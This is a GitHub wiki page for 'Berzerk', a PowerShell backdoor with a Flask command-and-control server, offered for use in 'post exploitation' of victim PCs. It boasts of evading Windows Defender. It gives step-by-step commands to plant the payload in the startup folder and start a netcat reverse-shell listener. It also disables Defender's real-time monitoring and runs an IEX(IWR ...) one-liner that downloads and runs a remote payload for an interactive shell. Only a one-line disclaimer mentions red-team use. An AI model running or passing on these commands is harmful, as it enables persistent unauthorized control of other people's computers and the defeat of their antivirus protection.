## Welcome to the Berzerk wiki!

***
 **Berzerk** is a post exploitation persistence maintaining backdoor along with **C2 (COMMAND & CONTROL )** server developed using python's Flask framework. Developed to be used only in post exploitation scenarios. The Power-shell payload `berzerk.ps1` provided is currently undetectable by the latest updated version of windows defender on windows 11 as of 8th April 2024 22:00 IST if used with proper obfuscation techniques. 

***
## Instructions to run the non-interactive shell 
* __Pre-requisites:__
	-  Latest version of python and flask. (KALI LINUX is required to use the interactive shell feature)

* __Setup on the victim PC__
	- Transfer the `berzerk.ps1` into the victim PC and preferably store it in the startup folder for future easy access, Change the IP and PORT as per your values

* __Setup on attacker PC__
  - Open your server in a terminal, go in the folder where the repository is cloned.
  - Configure the server IP and Port for the flask server in both `berzerk.py` and `detect_users.py` if required.
* __Run the attack__
     - Go to your terminal, and run:
     <br>```python detect_users.py```<br>
     
     You will see the available users with backdoor established. Make a note of the Hostname that you want to connect to.<br>
     - To pop into the shell of the desired user, run the following command:
        ```python berzerk.py <HOSTNAME>```

***
## Instructions to run the Interactive shell 

> As the tool has been developed for post-exploitation red team purposes we assume you already have the admin access before you setup the initial payload and you have spawned a non-interactive shell with admin rights.

For spawning an interactive shell we'll use the payload `berzerker.ps1` which is a combination of Power-shell and C#.
 
* We'll use netcat for listening to the incoming connection. Open a terminal on your Kali machine and run `stty raw -echo; (stty size; cat) | nc -lvnp PORT`. This will start up your listener.<br> <br><img src = "https://github.com/anonymous300502/Berzerk/blob/main/Sample_berzerk_photos/NETCAT_LISTENER_SAMPLE.png" width = "400"><br>


* In the backdoor shell execute the following command to turn off windows defender `Set-MpPreference -DisableRealtimeMonitoring $true`. This will turn the windows defender off while we setup our next payload.

* Now execute the following command `IEX(IWR https://raw.githubusercontent.com/anonymous300502/Berzerk/main/berzerker.ps1 -UseBasicParsing); Invoke-dopeboiShell IP PORT`. This will download the payload and run it and you'll receive an interactive shell in your terminal where netcat was listening.<br>
<br><img src = "https://github.com/anonymous300502/Berzerk/blob/main/Sample_berzerk_photos/invoking_new_payload.png" width = "1000"><br>


* INTERACTIVE SHELL : <br>
 <br><img src = "https://github.com/anonymous300502/Berzerk/blob/main/Sample_berzerk_photos/interactive_shell.png" width = "700"><br>
<br>
 * INTERACTIVE SHELL WITHIN CMD: <br>
<br><img src = "https://github.com/anonymous300502/Berzerk/blob/main/Sample_berzerk_photos/interactive_shell_within_cmd.png" width = "700"><br>
	
***
> PLEASE USE THIS ONLY WITH PRIOR PERMISSION OR FOR RED TEAM PURPOSES ONLY, THANK YOU :) 